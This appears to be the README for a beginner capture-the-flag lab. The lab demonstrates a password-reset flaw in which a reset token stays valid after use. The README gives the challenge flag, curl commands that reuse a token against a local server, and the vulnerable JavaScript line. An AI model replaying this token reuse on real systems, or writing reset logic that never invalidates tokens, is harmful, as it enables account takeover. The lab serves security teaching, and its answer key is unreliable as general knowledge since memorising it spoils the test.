# Password-Reset Logic Flaw — Easy

**Category:** 08-business-logic
**Flag:** `FLAG{password_reset_flaw_easy_ok}`

## Objective

Use a reset token once. See if it still works a second time.

## Run

```bash
./run.sh   # port 16501
```

## Curl

```bash
TOKEN=$(curl -s -X POST http://localhost:16501/api/reset/request -H 'Content-Type: application/json' -d '{"username":"victim"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X POST http://localhost:16501/api/reset/confirm -H 'Content-Type: application/json' -d "{\"token\":\"$TOKEN\",\"newPassword\":\"first\"}"
curl -s -X POST http://localhost:16501/api/reset/confirm -H 'Content-Type: application/json' -d "{\"token\":\"$TOKEN\",\"newPassword\":\"second\"}"
```

## The Bug

```js
users[username].password = String(newPassword || '');   // 🚨 token is never deleted/marked used afterward
```

A token that stays valid after it's already been used isn't really
single-use — anyone who captures it once (a shared inbox, a browser
history, a logging system that shouldn't have logged it) can reset the
password again at any time.
